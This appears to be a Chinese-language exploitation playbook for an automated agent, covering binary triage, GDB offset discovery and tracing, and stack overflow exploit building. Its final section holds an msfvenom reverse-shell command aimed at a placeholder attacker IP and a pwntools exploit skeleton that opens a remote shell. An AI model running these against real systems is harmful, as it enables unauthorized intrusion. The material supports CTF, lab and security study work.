# 二进制逆向与栈溢出调试手册 (Binary Analysis & Stack BOF Playbooks)

> 汇聚二进制静态逆向、缓解机制分析与非交互 GDB 动态调试的通用规范。采用 ExpeL 规则状态机维护。

---

## 静态初筛与编译缓解机制审计 (Static Triage & Mitigations) <a id="static-triage"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 获得可疑或未知可执行二进制文件（如 ELF / PE）；
- 需要评估其安全防护措施（NX / ASLR / PIE / Canary）以确定后续利用可行性。

### 2. 标准排查作业流 (SOP)
```bash
# 1. 基础属性与架构信息
file <BINARY_PATH>

# 2. 检查编译缓解机制 (NX, PIE, Stack Canary, RELRO)
pwn checksec <BINARY_PATH>

# 3. 提取可见字符串与敏感特征 (密码、硬编码密钥、危险函数引用)
strings -a <BINARY_PATH> | grep -E "strcpy|gets|sprintf|system|exec|sh|bash"

# 4. 查看导入表与符号列表
objdump -t <BINARY_PATH> 2>/dev/null
readelf -s <BINARY_PATH> 2>/dev/null
```

---

## GDB 批量调试与精准偏移测量 (Crash & Offset Discovery) <a id="gdb-offset"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 目标程序存在输入长度未校验导致的崩溃；
- 需要在自动化/非交互终端环境下快速定位控制流寄存器（EIP / RIP）覆盖偏移。

### 2. 标准排查作业流 (SOP)
```bash
# 1. 生成模式字符串 (Pattern) 并保存为输入探针
python3 -c "from pwn import cyclic; print(cyclic(1000).decode('latin1'))" > /tmp/pattern.txt

# 2. 非交互式使用 GDB 批处理模式捕获崩溃与寄存器状态
gdb -batch -ex "r < /tmp/pattern.txt" -ex "info registers" <BINARY_PATH>

# 3. 根据崩溃时 EIP/RIP 的十六进制值反算精准偏移
# 例如崩溃时 EIP 为 0x6161616c:
python3 -c "from pwn import cyclic_find; print('Offset:', cyclic_find(0x6161616c))"
```

---

## GDB 批处理与自动化脚本 (GDB Scripting) <a id="gdb-scripting"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 需跟踪程序关键函数调用，自动打印参数、返回值或内存变量，无需人工交互下断点。

### 2. 标准作业流 (SOP)
```bash
# 编写自动化断点探测脚本
cat << 'EOF' > /tmp/trace.py
import gdb

class TraceBP(gdb.Breakpoint):
    def stop(self):
        # 读取寄存器或内存（例如 x86 的 esp/eax，或 x86_64 的 rdi）
        rdi = int(gdb.parse_and_eval("$rdi")) if "$rdi" in gdb.execute("info registers", to_string=True) else int(gdb.parse_and_eval("$esp"))
        try:
            mem = gdb.inferiors()[0].read_memory(rdi, 32).tobytes()
            print(f"[AEGIS-TRACE] Memory at input: {mem}")
        except Exception as e:
            print(f"[AEGIS-TRACE] Read error: {e}")
        return False  # 不中断执行，仅记录回显

TraceBP("main")
gdb.execute("run")
EOF

# 非交互静默批处理执行
gdb -batch -x /tmp/trace.py <BINARY_PATH>
```


---

## 坏字符排查与利用原型构建 (Badchars & Exploit Skeleton) <a id="bof-exploit"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 已确定溢出偏移，需探测被输入函数截断的字节（如 `\x00`, `\x0a`, `\x0d`）；
- 查找无 ASLR/PIE 的跳转指令（如 `JMP ESP` 或 ROP Gadgets）。

### 2. 标准排查作业流 (SOP)
```bash
# 1. 查找模块内的静态跳转跳板 (JMP ESP / CALL ESP)
ROPgadget --binary <BINARY_PATH> --only "jmp|call" | grep -i "esp"

# 2. 生成排除坏字符的通用 Shellcode (例如排除空字节与回车换行)
# 必须带 -b '\x00\x0a\x0d'，防止被 strcpy / recv 截断导致控制流失效
msfvenom -p linux/x86/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=<LPORT> -b '\x00\x0a\x0d' -f python -v shellcode
# 或在纯本地执行场景生成 execve("/bin/sh") Shellcode (排查坏字符)
msfvenom -p linux/x86/exec CMD=/bin/sh -b '\x00\x0a\x0d' -f python -v shellcode

# 3. 构造通用 pwntools 脚本骨架 (本地与远程通用验证)
```

```python
#!/usr/bin/env python3
import sys
from pwn import *

# 目标配置
target_host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
target_port = int(sys.argv[2]) if len(sys.argv) > 2 else 9999

offset = 524               # 经 GDB 计算的实际偏移
ret_addr = p32(0x08041234) # 经 ROPgadget 定位的 JMP ESP 地址
nop_sled = b"\x90" * 32    # 滑行区，容纳执行初期的堆栈微调
# 注意：shellcode 必须确保不包含 \x00, \x0a, \x0d 等坏字符
shellcode = b"..."         # 经 msfvenom -b 过滤生成的指令

payload = b"A" * offset + ret_addr + nop_sled + shellcode

io = remote(target_host, target_port)
io.sendline(payload)
io.interactive()
```

